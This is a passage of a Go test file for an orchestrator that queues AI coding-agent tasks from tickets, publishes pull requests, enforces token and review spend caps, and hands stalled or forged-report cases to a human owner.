	if err := os.WriteFile(forged, []byte(`{"task_id":"","outcome":"needs_human","reason":"forged"}`), 0o600); err != nil {
		t.Fatal(err)
	}
	// The report is rejected, which the pass reports.
	if err := e.o.Tick(ctx); err == nil {
		t.Fatal("a rejected report must be reported")
	}
	if r := e.want(t, store.Declined); strings.Contains(r.Reason, "forged") {
		t.Fatalf("record = %+v", r)
	}
}

func TestAPoisonReportDoesntStormTheQueue(t *testing.T) {
	e := newEnv(t)
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	// The worker's report is garbage. It is rejected, the task counts as
	// lost, and it is retried only up to the limit.
	_, claim, _, _ := e.q.Claim()
	os.WriteFile(filepath.Join(e.q.Root, "done", claim), []byte("{garbage"), 0o600)
	os.Remove(filepath.Join(e.q.Root, "claimed", claim))
	for i := 0; i < 10; i++ {
		e.o.Tick(ctx)
		if it, c, ok, _ := e.q.Claim(); ok {
			os.Remove(filepath.Join(e.q.Root, "claimed", c))
			_ = it
		}
	}
	r := e.want(t, store.Waiting)
	if r.Attempts != 3 {
		t.Fatalf("attempts = %d; a lost task must stop at the limit", r.Attempts)
	}
}

func TestANoteThatWontPostDoesntHoldTheWork(t *testing.T) {
	e := newEnv(t)
	e.o.Triager = decline{}
	e.src.commentErr = errors.New("comment too long")
	e.o.Tick(ctx)
	r := e.want(t, store.Declined)
	if r.Note == "" {
		t.Fatal("the note was dropped at once instead of kept for another try")
	}
	for i := 0; i < postAttempts+1; i++ {
		e.o.Tick(ctx)
	}
	r = e.want(t, store.Declined)
	if r.Note != "" || !strings.Contains(r.History[len(r.History)-1].Why, "gave up posting") {
		t.Fatalf("record = %+v; the note must be dropped after its tries, with a reason", r)
	}
}

func TestFixRoundFailuresAreCountedHere(t *testing.T) {
	e := newEnv(t)
	toPublished(t, e)
	fix := task.Task{ID: "kodalitywasm-pr7-r1", Kind: task.KindResolve, PR: &task.PullRequest{Number: 7, Round: 1, HeadSHA: "abc"}}
	for i := 0; i < fixFailures; i++ {
		e.gh.plans = append(e.gh.plans, flow.Plan{Task: &fix})
	}
	for i := 0; i < fixFailures; i++ {
		e.tick(t)
		e.want(t, store.Fixing)
		// The worker failed before it could write a result: only the report says so.
		e.work(t, task.Failed, "repo config unreadable")
	}
	e.tick(t)
	r := e.want(t, store.Waiting)
	if len(e.gh.handOffs) != 1 || !strings.Contains(e.gh.handOffs[0], "failed 3 times") || r.HandOff != "" {
		t.Fatalf("handoffs = %v, record = %+v", e.gh.handOffs, r)
	}
}

func TestATicketsSpendIsCountedAcrossItsRuns(t *testing.T) {
	e := newEnv(t)
	e.spend = repoconfig.Spend{MaxTokens: 1_500_000}
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	e.uses("KW-12", 300_000, 1)
	e.work(t, task.Failed, "the review failed")
	e.tick(t)
	if r := e.want(t, store.Queued); r.Tokens != 300_000 || r.Reviews != 1 || r.Attempts != 2 {
		t.Fatalf("record = %+v; under the cap, a failed run is tried again", r)
	}
	// The second run claims far more than its budget can spend: it counts
	// as twice its 750,000-token budget, which crosses the cap.
	e.uses("KW-12", 1<<62, 9)
	e.work(t, task.Failed, "the review failed again")
	e.tick(t)
	r := e.want(t, store.Waiting)
	if r.Tokens != 1_800_000 || r.Reviews != 4 || r.Attempts != 2 {
		t.Fatalf("record = %+v; over the cap, no run starts, and a claim is cut to what a run can spend", r)
	}
	if len(e.src.comments) != 1 || !strings.Contains(e.src.comments[0], "spend cap") || !strings.Contains(e.src.comments[0], "1800000 tokens") {
		t.Fatalf("comments = %q; the ticket is told why", e.src.comments)
	}
	if pending, _ := e.q.Pending("KW-12"); pending {
		t.Fatal("a run over the cap was queued")
	}
}

func TestAFixRoundOverTheSpendCapIsHandedOff(t *testing.T) {
	e := newEnv(t)
	e.spend = repoconfig.Spend{MaxReviews: 2}
	e.uses("KW-12", 100_000, 2)
	toPublished(t, e)
	// A message that failed to post before: the handoff starts its tries
	// afresh, and goes out at once.
	rec := e.record(t)
	rec.PostAttempts = 2
	if err := e.table.Put(rec); err != nil {
		t.Fatal(err)
	}
	fix := task.Task{ID: "kodalitywasm-pr7-r1", Kind: task.KindResolve, PR: &task.PullRequest{Number: 7, Round: 1, HeadSHA: "abc"}}
	e.gh.plans = []flow.Plan{{Task: &fix, Reason: "1 unanswered threads"}}
	e.tick(t)
	r := e.want(t, store.Waiting)
	if len(e.gh.handOffs) != 1 || !strings.Contains(e.gh.handOffs[0], "2 CodeRabbit reviews") {
		t.Fatalf("handoffs = %q, record = %+v; the pull request goes to its owner", e.gh.handOffs, r)
	}
	if pending, _ := e.q.Pending(fix.ID); pending {
		t.Fatal("a fix round over the cap was queued")
	}
	// A round planned without the owner's review lifting the label, as
	// after someone else took it off, starts nothing: the spend holds.
	e.gh.plans = []flow.Plan{{Task: &fix, Reason: "the label was taken off"}}
	e.tick(t)
	if r := e.want(t, store.Waiting); r.Reviews != 2 {
		t.Fatalf("record = %+v; only the owner's review starts the spend again", r)
	}
	// The owner's review starts the agent again, and its spend with it.
	e.gh.plans = []flow.Plan{{Task: &fix, Reason: "the owner reviewed", Decision: resolve.Decision{Act: true, Unlabel: true}}}
	e.tick(t)
	if r := e.want(t, store.Fixing); r.Tokens != 0 || r.Reviews != 0 {
		t.Fatalf("record = %+v; the owner's review restarts the spend", r)
	}
}

func TestAReportIsAppliedOnce(t *testing.T) {
	e := newEnv(t)
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	e.uses("KW-12", 300_000, 1)
	e.work(t, task.Failed, "the review failed")
	// The pass saves the record but can't acknowledge the report.
	results, names, err := e.q.Results()
	if err != nil || len(names) != 1 {
		t.Fatalf("results = %v, %v", names, err)
	}
	report, err := json.Marshal(results[0])
	if err != nil {
		t.Fatal(err)
	}
	e.tick(t)
	if err := os.WriteFile(filepath.Join(e.q.Root, "done", names[0]), report, 0o600); err != nil {
		t.Fatal(err)
	}
	e.tick(t)
	if r := e.want(t, store.Queued); r.Tokens != 300_000 || r.Attempts != 2 {
		t.Fatalf("record = %+v; a report seen again isn't applied again", r)
	}
	if left, _, _ := e.q.Results(); len(left) != 0 {
		t.Fatalf("reports left = %d; the one seen again is acknowledged", len(left))
	}
}

func TestAResultLeftByAnEarlierRunCountsOnce(t *testing.T) {
	e := newEnv(t)
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	e.uses("KW-12", 300_000, 1)
	e.work(t, task.Failed, "the review failed")
	e.tick(t)
	// The next run fails before it clears its outputs: its result.json is
	// still the first run's.
	e.work(t, task.Failed, "the repo config didn't load")
	e.tick(t)
	if r := e.want(t, store.Queued); r.Tokens != 300_000 || r.Reviews != 1 || r.Attempts != 3 {
		t.Fatalf("record = %+v; an earlier run's result counts once", r)
	}
}

func TestAResultFromTheFutureCountsNothing(t *testing.T) {
	e := newEnv(t)
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	// A worker whose clock is a day ahead, or that lies. Counted, its result
	// would leave every later one uncounted.
	e.used["KW-12"] = task.Result{TaskID: "KW-12", TotalTokens: 300_000, ReviewsUsed: 1, FinishedAt: e.o.Now().Add(24 * time.Hour)}
	e.work(t, task.Failed, "the review failed")
	e.tick(t)
	e.uses("KW-12", 100_000, 1)
	e.work(t, task.Failed, "the review failed")
	e.tick(t)
	if r := e.want(t, store.Queued); r.Tokens != 100_000 || r.Reviews != 1 {
		t.Fatalf("record = %+v; the later run must still count", r)
	}
}

func TestAResultThatCantBeReadCountsNothing(t *testing.T) {
	e := newEnv(t)
	e.spend = repoconfig.Spend{MaxTokens: 10_000}
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	e.work(t, task.Failed, "lost its files")
	e.tick(t)
	if r := e.want(t, store.Queued); r.Tokens != 0 || r.Attempts != 2 {
		t.Fatalf("record = %+v", r)
	}
}

func TestRetryStartsTheSpendAgain(t *testing.T) {
	e := newEnv(t)
	e.spend = repoconfig.Spend{MaxTokens: 10_000}
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	e.uses("KW-12", 50_000, 1)
	e.work(t, task.Failed, "too big")
	e.tick(t)
	e.want(t, store.Waiting)
	if err := e.o.Retry("KW-12"); err != nil {
		t.Fatal(err)
	}
	if r := e.want(t, store.Found); r.Tokens != 0 || r.Reviews != 0 {
		t.Fatalf("record = %+v; a retry starts the spend again", r)
	}
}

func TestEachRunIsIssuedAnew(t *testing.T) {
	e := newEnv(t)
	e.spend = repoconfig.Spend{MaxTokens: 10_000}
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	first := e.want(t, store.Queued).Task.Issued
	if first.IsZero() {
		t.Fatal("a queued task must say when it was issued: publishing keeps its record for one run")
	}
	e.uses("KW-12", 50_000, 1)
	e.work(t, task.Failed, "too big")
	e.tick(t)
	e.want(t, store.Waiting)
	if err := e.o.Retry("KW-12"); err != nil {
		t.Fatal(err)
	}
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	if again := e.want(t, store.Queued).Task.Issued; !again.After(first) {
		t.Fatalf("issued at %v, then at %v; a retry is a run of its own", first, again)
	}
}

func TestAPullRequestThatCantBeReadGoesToAPersonADayOn(t *testing.T) {
	for name, fail := range map[string]func(e *env){
		"its review": func(e *env) { e.gh.planFails, e.gh.planErr = 1000, errors.New("GraphQL: the query is too complex") },
		"its state":  func(e *env) { e.gh.stateErr = errors.New("GitHub API 502") },
	} {
		e := newEnv(t)
		toPublished(t, e)
		fail(e)
		e.o.Tick(ctx)
		if r := e.want(t, store.Published); r.ReadFailingSince.IsZero() {
			t.Fatalf("%s: record = %+v; a failed read is noted", name, r)
		}
		e.jump(23 * time.Hour)
		e.o.Tick(ctx)
		e.want(t, store.Published)
		e.jump(2 * time.Hour)
		e.o.Tick(ctx)
		r := e.want(t, store.Waiting)
		if len(e.gh.handOffs) != 1 || !strings.Contains(e.gh.handOffs[0], "has failed since") || !r.ReadFailingSince.IsZero() {
			t.Fatalf("%s: handoffs = %q, record = %+v; after a day the pull request goes to its owner", name, e.gh.handOffs, r)
		}
		// Waiting for its owner, failures aren't counted again, however long
		// they last.
		for i := 0; i < 3; i++ {
			e.jump(25 * time.Hour)
			e.o.Tick(ctx)
		}
		if r := e.record(t); len(e.gh.handOffs) != 1 || !r.ReadFailingSince.IsZero() {
			t.Fatalf("%s: handoffs = %q; a pull request with a person isn't handed off again", name, e.gh.handOffs)
		}
	}
}

func TestAReadThatWorksStartsTheDayAgain(t *testing.T) {
	for name, between := range map[string]func(e *env){
		"a round planned":     func(e *env) { e.gh.planFails = 0 },
		"acting failed after": func(e *env) { e.gh.planFails, e.gh.planErr = 1, fmt.Errorf("%w: GitHub API 403", flow.ErrActing) },
	} {
		e := newEnv(t)
		toPublished(t, e)
		e.gh.planFails, e.gh.planErr = 1, errors.New("GitHub API 502")
		e.o.Tick(ctx)
		between(e)
		e.jump(time.Hour)
		e.o.Tick(ctx)
		if r := e.want(t, store.Published); !r.ReadFailingSince.IsZero() {
			t.Fatalf("%s: record = %+v; a read that worked clears the failures", name, r)
		}
		// A day of failing from here is a day from the next failure on.
		e.gh.planFails, e.gh.planErr = 1000, errors.New("GitHub API 502")
		e.jump(23 * time.Hour)
		e.o.Tick(ctx)
		e.jump(23 * time.Hour)
		e.o.Tick(ctx)
		e.want(t, store.Published)
	}
}

func TestAFailingLinkDoesntStallThePullRequest(t *testing.T) {
	e := newEnv(t)
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	e.work(t, task.ReadyForPR, "clean")
	e.src.linkErr = errors.New("the ticket was deleted")
	e.gh.state = flow.PRMerged
	e.o.Tick(ctx)
	e.o.Tick(ctx)
	if r := e.want(t, store.Merged); r.Linked {
		t.Fatal("linked although every link failed")
	}
}

func TestPublishingThatKeepsFailingGoesToAPerson(t *testing.T) {
	e := newEnv(t)
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	e.work(t, task.ReadyForPR, "clean")
	e.gh.publishErr = errors.New("lease rejected")
	for i := 0; i < publishFailures; i++ {
		e.o.Tick(ctx)
	}
	e.want(t, store.Waiting)
	if len(e.src.comments) != 1 || !strings.Contains(e.src.comments[0], "publishing failed") {
		t.Fatalf("comments = %v", e.src.comments)
	}
}

func TestATaskAlreadyPublishedIsPublished(t *testing.T) {
	e := newEnv(t)
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	e.work(t, task.ReadyForPR, "clean")
	// A pass published it, then stopped before it saved the record.
	e.gh.publishErr = fmt.Errorf("KW-12 was %w", flow.ErrAlreadyPublished)
	e.gh.partial = flow.Published{PR: 7, URL: "https://github.com/o/r/pull/7", Commit: "abc"}
	e.tick(t)
	if r := e.want(t, store.Published); r.PR != 7 || r.Failures != 0 {
		t.Fatalf("record = %+v", r)
	}
}

func TestAPullRequestAFailingPublishOpenedIsKept(t *testing.T) {
	e := newEnv(t)
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	e.work(t, task.ReadyForPR, "clean")
	// It opened ready, and asking for review failed every time.
	e.gh.publishErr = errors.New("request review: 502")
	e.gh.partial = flow.Published{PR: 7, URL: "https://github.com/o/r/pull/7", Commit: "abc"}
	for i := 0; i < publishFailures; i++ {
		e.o.Tick(ctx)
	}
	if r := e.want(t, store.Waiting); r.PR != 7 || r.PRURL != "https://github.com/o/r/pull/7" {
		t.Fatalf("record = %+v; the pull request is open, and the ticket's", r)
	}
	// So a retry, which would start the ticket over beside it, is refused,
	// and the handoff goes on the pull request.
	if err := e.o.Retry("KW-12"); err == nil {
		t.Fatal("retried a ticket whose pull request is open")
	}
	e.o.Tick(ctx)
	if len(e.gh.handOffs) != 1 || !strings.Contains(e.gh.handOffs[0], "publishing failed") || len(e.src.comments) != 0 {
		t.Fatalf("handoffs = %v, ticket comments = %v", e.gh.handOffs, e.src.comments)
	}
}

func TestRecordIDsNeverCollide(t *testing.T) {
	a := RecordID(tickets.Ticket{Key: "acme-web/app#1"})
	b := RecordID(tickets.Ticket{Key: "acme/web-app#1"})
	if a == b {
		t.Fatalf("%q and %q share a record", "acme-web/app#1", "acme/web-app#1")
	}
	long := RecordID(tickets.Ticket{Key: strings.Repeat("organization", 8) + "/" + strings.Repeat("repository", 8) + "#123456"})
	if len(long) > 64 || !idOK(long) {
		t.Fatalf("RecordID() = %q (%d)", long, len(long))
	}
	if RecordID(tickets.Ticket{Key: "KW-12"}) != "KW-12" {
		t.Fatal("a Jira key must be used as it is")
	}
}

func idOK(id string) bool { return plainID.MatchString(id) }

type partialSource struct{ fakeSource }

func (p *partialSource) Find(ctx context.Context) ([]tickets.Ticket, error) {
	found, _ := p.fakeSource.Find(ctx)
	return found, errors.New("still more results after 20 pages")
}

func TestAPartialSearchStillTakesWhatItFound(t *testing.T) {
	e := newEnv(t)
	ps := &partialSource{fakeSource: *e.src}
	if err := e.o.intake(ctx, []tickets.Source{ps}); err == nil {
		t.Fatal("the partial search must be reported")
	}
	e.want(t, store.Found)
}

type planner struct{}

func (planner) Plan(context.Context, store.Record) (string, error) {
	return "Edit astro.config.mjs.", nil
}

func TestAReviewStepThatKeepsFailingGoesToAPerson(t *testing.T) {
	e := newEnv(t)
	toPublished(t, e)
	// Reads that fail are tried again, however often.
	e.gh.planFails, e.gh.planErr = 2*publishFailures, errors.New("read the pull request: GitHub API 502")
	for i := 0; i < 2*publishFailures; i++ {
		e.o.Tick(ctx)
	}
	if r := e.want(t, store.Published); r.Failures != 0 || len(e.gh.handOffs) != 0 {
		t.Fatalf("failures = %d, handoffs %q; a failed read isn't counted", r.Failures, e.gh.handOffs)
	}
	// Failures to act short of the limit, then one that works: the count starts again.
	e.gh.planFails, e.gh.planErr = publishFailures-1, fmt.Errorf("%w: mark the pull request ready: GitHub API 403", flow.ErrActing)
	for i := 0; i < publishFailures-1; i++ {
		if err := e.o.Tick(ctx); err == nil {
			t.Fatal("a failed review step must be reported")
		}
	}
	e.tick(t)
	if r := e.want(t, store.Published); r.Failures != 0 {
		t.Fatalf("failures = %d after a review step that worked", r.Failures)
	}
	// As many in a row as publishing gets: the pull request goes to a person.
	e.gh.planFails = publishFailures
	for i := 0; i < publishFailures; i++ {
		e.o.Tick(ctx)
	}
	e.want(t, store.Waiting)
	if len(e.gh.handOffs) != 1 || !strings.Contains(e.gh.handOffs[0], "403") {
		t.Fatalf("handoffs = %q; the owner must be told why", e.gh.handOffs)
	}
	// Waiting for a person, failures are reported but not counted again.
	e.gh.planFails = publishFailures
	for i := 0; i < publishFailures; i++ {
		e.o.Tick(ctx)
	}
	if len(e.gh.handOffs) != 1 {
		t.Fatalf("handoffs = %q; a pull request with a person isn't handed off again", e.gh.handOffs)
	}
}

func TestAskingCodeRabbitIsRecorded(t *testing.T) {
	e := newEnv(t)
	toPublished(t, e)
	e.gh.plans = []flow.Plan{{Asked: true, Reason: "asking CodeRabbit to review abc1234"}}
	e.tick(t)
	r := e.want(t, store.Published)
	if last := r.History[len(r.History)-1]; !strings.Contains(last.Why, "asking CodeRabbit") {
		t.Fatalf("history ends with %+v; asking CodeRabbit must be recorded", last)
	}
}

func TestUpdatingABranchIsRecorded(t *testing.T) {
	e := newEnv(t)
	toPublished(t, e)
	e.gh.plans = []flow.Plan{{Updated: true, Reason: "behind main, which the repository requires it to be current with"}}
	e.tick(t)
	r := e.want(t, store.Published)
	if last := r.History[len(r.History)-1]; !strings.Contains(last.Why, "behind main") {
		t.Fatalf("history ends with %+v; updating the branch must be recorded", last)
	}
}

func TestADraftGoingReadyIsRecorded(t *testing.T) {
	e := newEnv(t)
	toPublished(t, e)
	e.gh.plans = []flow.Plan{{Promoted: true, Reason: "ready for review: CodeRabbit reviewed abc1234, and nothing is left to do"}}
	e.tick(t)
	r := e.want(t, store.Published)
	if last := r.History[len(r.History)-1]; !strings.Contains(last.Why, "ready for review") {
		t.Fatalf("history ends with %+v; going ready must be recorded", last)
	}
}

// told records what the owner is told, as subtitle: message, and the
// links and groups of the notices.
func (e *env) told() *[]string {
	var got []string
	e.o.Notify = func(_ context.Context, n notify.Notice) error {
		got = append(got, n.Subtitle+": "+n.Message)
		e.links = append(e.links, n.Link)
		e.groups = append(e.groups, n.Group)
		return nil
	}
	return &got
}

func TestTheOwnerIsToldOnceWhenATicketNeedsThem(t *testing.T) {
	e := newEnv(t)
	told := e.told()
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	e.work(t, task.NeedsHuman, "which feed?")
	e.tick(t)
	e.want(t, store.Waiting)
	e.tick(t)
	if len(*told) != 1 || !strings.HasPrefix((*told)[0], "KW-12 needs you: ") || !strings.Contains((*told)[0], "which feed?") {
		t.Fatalf("told %q", *told)
	}
	// With no pull request, a click opens the ticket.
	if e.links[0] != e.ticket.URL {
		t.Fatalf("links %q", e.links)
	}
}

func TestAnUnreviewedChangeIsPublishedForTheOwner(t *testing.T) {
	e := newEnv(t)
	told := e.told()
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	why := "every check passed, but the CodeRabbit review failed to run: exit status 1"
	e.gh.unreviewed = why
	e.work(t, task.Unreviewed, why)
	e.tick(t)
	// Verified, as a clean change is, then published and handed over.
	r := e.want(t, store.Waiting)
	if r.PR != 7 || len(e.gh.published) != 1 || r.Reason != "handed to the owner on the pull request, which no CodeRabbit review covers: "+why {
		t.Fatalf("record = %+v", r)
	}
	// Linked on the ticket at once, as any new pull request is.
	if !r.Linked || len(e.src.links) != 1 {
		t.Fatalf("linked %v, links %v; the ticket hears of its pull request as it opens", r.Linked, e.src.links)
	}
	if h := r.History; len(h) < 2 || h[len(h)-2].To != store.Verified || !strings.Contains(h[len(h)-2].Why, why) {
		t.Fatalf("history = %+v", h)
	}
	if len(*told) != 1 || !strings.HasPrefix((*told)[0], "KW-12 needs you: ") || !strings.Contains((*told)[0], why) || e.links[0] != "https://github.com/o/r/pull/7" {
		t.Fatalf("told %q, links %q; the owner hears of it, and a click opens the pull request", *told, e.links)
	}
	// It is the owner's now: it waits for them, and is watched to its end.
	e.gh.state = flow.PRMerged
	e.tick(t)
	e.want(t, store.Merged)
}

func TestTheOwnerIsToldWhenAPullRequestGoesReady(t *testing.T) {
	e := newEnv(t)
	told := e.told()
	toPublished(t, e)
	if len(*told) != 0 {
		t.Fatalf("told %q; a draft opening needs no one yet", *told)
	}
	e.gh.plans = []flow.Plan{{Promoted: true, Reason: "ready for review: CodeRabbit reviewed abc1234, and nothing is left to do"}}
	e.tick(t)
	if len(*told) != 1 || (*told)[0] != "KW-12 is ready for review: CodeRabbit reviewed abc1234, and nothing is left to do" {
		t.Fatalf("told %q", *told)
	}
	// A click opens the pull request, and a later notice replaces this one.
	if e.links[0] != "https://github.com/o/r/pull/7" || e.groups[0] != "KW-12" {
		t.Fatalf("links %q, groups %q", e.links, e.groups)
	}
}

func TestTheOwnerIsToldOfAHandoff(t *testing.T) {
	e := newEnv(t)
	told := e.told()
	toPublished(t, e)
	e.gh.plans = []flow.Plan{{HandedOff: true, Reason: "3 fix rounds ran, the most allowed"}}
	e.tick(t)
	e.want(t, store.Waiting)
	if len(*told) != 1 || (*told)[0] != "KW-12 needs you: 3 fix rounds ran, the most allowed" {
		t.Fatalf("told %q", *told)
	}
}

func TestTheOwnerIsToldOfAnApprovalToGive(t *testing.T) {
	e := newEnv(t)
	e.o.Planner = planner{}
	told := e.told()
	toApproval(t, e)
	e.tick(t)
	if len(*told) != 1 || !strings.HasPrefix((*told)[0], "KW-12 waits for your approval: ") {
		t.Fatalf("told %q", *told)
	}
}

func TestANoticeThatFailsHoldsNothingUp(t *testing.T) {
	e := newEnv(t)
	e.o.Notify = func(context.Context, notify.Notice) error {
		return errors.New("show a notification: osascript failed")
	}
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	e.work(t, task.NeedsHuman, "which feed?")
	if err := e.o.Tick(ctx); err == nil || !strings.Contains(err.Error(), "osascript failed") {
		t.Fatalf("Tick() = %v; a failed notice is reported", err)
	}
	e.want(t, store.Waiting)
	if len(e.src.comments) != 1 {
		t.Fatalf("comments = %v; the note still goes out", e.src.comments)
	}
}

func TestAFixRoundThatOnlyAnsweredSaysSo(t *testing.T) {
	e := newEnv(t)
	toPublished(t, e)
	fix := task.Task{ID: "kodalitywasm-pr7-r1", Kind: task.KindResolve, PR: &task.PullRequest{Number: 7, Round: 1}}
	e.gh.plans = []flow.Plan{{Task: &fix}}
	e.tick(t)
	e.work(t, task.ReadyForPR, "the agent answered every thread without changing anything")
	e.gh.answerOnly = true
	e.tick(t)
	if r := e.want(t, store.Published); r.Reason != "answered the review threads without a change" {
		t.Fatalf("reason = %q", r.Reason)
	}
}

func TestATicketThatNamesNoRepoWaitsAndGoesOnOnceItNamesOne(t *testing.T) {
	e := newEnv(t)
	unrouted := e.ticket
	unrouted.Repo = ""
	unrouted.Unrouted = "The agent can't tell which repo this ticket is for: it names none of this project's repos. Add a label naming its repo, such as repo:android-app; this project's repos are android-app, ios-app."
	e.src.tickets["KW-12"] = unrouted
	e.tick(t)
	r := e.want(t, store.Waiting)
	if len(e.src.comments) != 1 || !strings.Contains(e.src.comments[0], "repo:android-app") || !strings.Contains(e.src.comments[0], "next pass") {
		t.Fatalf("comments = %v; one note, saying how to name a repo", e.src.comments)
	}
	if !strings.Contains(r.Reason, "can't tell which repo") {
		t.Fatalf("reason = %q", r.Reason)
	}
	// Until it names one, nothing more happens, and nothing more is said.
	e.tick(t)
	e.tick(t)
	e.want(t, store.Waiting)
	if len(e.src.comments) != 1 {
		t.Fatalf("comments = %v; the note goes once", e.src.comments)
	}
	// The owner adds the label: the next pass takes it up, with no retry.
	routed := e.ticket
	routed.Repo = "android-app"
	e.src.tickets["KW-12"] = routed
	e.tick(t)
	if r := e.want(t, store.Found); r.Ticket.Repo != "android-app" || !strings.Contains(r.Reason, "names its repo, android-app") {
		t.Fatalf("record = %+v", r)
	}
	for i := 0; i < 3; i++ {
		e.tick(t)
	}
	if r := e.want(t, store.Queued); r.Task.Repo != "android-app" {
		t.Fatalf("task repo = %q; the work goes where the ticket said", r.Task.Repo)
	}
}

func TestATicketMovedToAnotherRepoWhileItWaitsForApprovalPlansAgain(t *testing.T) {
	e := newEnv(t)
	toApproval(t, e)
	tk := e.src.tickets["KW-12"]
	tk.Repo = "ios-app"
	e.src.tickets["KW-12"] = tk
	e.tick(t)
	e.want(t, store.Found)
}

func TestARecordKeepsEachRunsModelAndTokens(t *testing.T) {
	e := newEnv(t)
	for range 3 {
		e.tick(t)
	}
	flash := task.Model{ID: "gemini-3.8-flash-high", Label: "Gemini 3.8 Flash (High)", Effort: "high"}
	e.used["KW-12"] = task.Result{TaskID: "KW-12", Outcome: task.Failed, Model: &flash, ReviewsUsed: 1, TotalTokens: 3000, FinishedAt: e.o.Now(),
		Rounds: []task.Round{{N: 1, Usage: task.Usage{Input: 900, Output: 100, Thinking: 50, CacheRead: 5000}}, {N: 2, Usage: task.Usage{Input: 1800, Output: 200, Thinking: 100, CacheRead: 10000}}}}
	e.work(t, task.Failed, "the review failed")
	e.tick(t)
	r := e.want(t, store.Queued)
	want := store.Run{TaskID: "KW-12", FinishedAt: e.used["KW-12"].FinishedAt, Outcome: "failed", Model: flash, Rounds: 2,
		Usage: task.Usage{Input: 2700, Output: 300, Thinking: 150, CacheRead: 15000}, Reviews: 1, Why: "the built-in default"}
	if len(r.Runs) != 1 || r.Runs[0] != want {
		t.Fatalf("Runs = %+v; want %+v", r.Runs, want)
	}

	// The result is the worker's claim: a forged one is cut to what a run
	// of the task can spend, in rounds and tokens, and its model's names to
	// a line.
	many := make([]task.Round, 50)
	for i := range many {
		many[i] = task.Round{N: i + 1, Usage: task.Usage{Input: 1 << 60, Output: 1 << 60, Thinking: 1 << 60, CacheRead: 1 << 60}}
	}
	long := strings.Repeat("Gemini ", 100)
	e.used["KW-12"] = task.Result{TaskID: "KW-12", Outcome: task.Failed, Model: &task.Model{ID: long, Label: long, Effort: long}, ReviewsUsed: 1 << 30,
		FinishedAt: e.o.Now(), Rounds: many}
	e.work(t, task.Failed, "the review failed again")
	e.tick(t)
	r = e.record(t)
	b := r.Task.Budget
	got := r.Runs[len(r.Runs)-1]
	if got.Rounds != b.FixRounds()+1 || got.Usage.Input != 2*b.Tokens() || got.Usage.CacheRead != 200*b.Tokens() || got.Reviews != b.Reviews() {
		t.Errorf("a forged run kept as %+v", got)
	}
	if len([]rune(got.Model.Label)) != 100 || len([]rune(got.Model.ID)) != 100 || len([]rune(got.Model.Effort)) != 40 {
		t.Errorf("a forged model kept as %+v", got.Model)
	}
}
